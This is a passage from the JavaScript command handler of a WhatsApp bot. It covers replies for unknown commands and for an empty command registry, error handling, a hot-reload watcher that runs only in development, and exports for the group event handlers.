      // of staying silent — this surfaces sync/key problems immediately.
      const regStatus = getRemoteStatus();
      if (regStatus.count > 0) {
        // The registry is loaded, this name simply is not in it. Staying quiet
        // here is what "the bot is dead" looks like from the other side: the
        // message is delivered, nothing comes back, and there is no way to tell
        // a typo from an outage. Say so — but only in a DM, and only when the
        // message actually looked like a command (prefixed, or a single word in
        // no-prefix mode), so ordinary chat is never answered.
        if (!isGroup && (prefix !== "" || !budy.trim().includes(" "))) {
          if (process.env.LOG_MESSAGE_CONTENT === "true") {
            console.log(`[dispatch] no such command (registry has ${regStatus.count})`);
          }
          return mzazireply(
            `❓ *${prefix}${command}* is not a command.\n\n` +
            `Type *${prefix}menu* to see what this bot can do.`
          );
        }
      }
      if (regStatus.count === 0) {
        const why = !regStatus.keyConfigured
          ? "DATABASE_URL is not set — the bot cannot import commands from the shared Neon database"
          : regStatus.lastError
            ? `import failed: ${regStatus.lastError}`
            : "registry is empty";
        logSystem(`Command "${command}" ignored — no commands loaded (${why})`, "warn");
        if (!isGroup) {
          return mzazireply(
            `⚠️ Commands are not loaded yet.\n\nReason: ${why}\n\nRun .synccmd to retry the sync.`
          );
        }
      }
    }

  } catch (error) {
    logger.error('WhatsApp message handler error:', error);
    try {
      // The last thing a person sees after a failure should offer the way forward
      // rather than a dead end — hence the house reply, with its buttons.
      await mzazireply('❌ An error occurred while processing your command.');
    } catch (e) {}
  }
};

// ── Group event handlers ──────────────────────────────────────────────────────

// ── Exports ──────────────────────────────────────────────────────────────────


// ── Auto-reload (without restarting server) ──────────────────────────────
// ── At the top of case.js ──────────────────────────────────────────────────
// ── Your case handler ──────────────────────────────────────────────────────
// ... all your existing case code ...

// ── Auto-reload (FIXED) ──────────────────────────────────────────────────
let file = require.resolve(__filename);

// Only watch in development - prevents Pterodactyl restart
if (process.env.NODE_ENV !== 'production') {
  fs.watchFile(file, { interval: 1000 }, () => {
    fs.unwatchFile(file);
    
    // FIXED: Use logSystem instead of logger.info
    logSystem(`🔄 Reloading ${__filename}...`, 'info');
    
    try {
      // Clear cache and reload
      delete require.cache[file];
      const updated = require(file);
      
      // Update exports with new module
      Object.assign(module.exports, updated);
      
      logSystem(`✅ ${__filename} reloaded successfully!`, 'success');
    } catch (error) {
      logSystem(`❌ Reload failed: ${error.message}`, 'error');
    }
  });
}

// ── Exports ──────────────────────────────────────────────────────────────────
module.exports.handleGroupParticipantsUpdate = handleGroupParticipantsUpdate;
module.exports.handleGroupsUpdateEvent = handleGroupsUpdateEvent;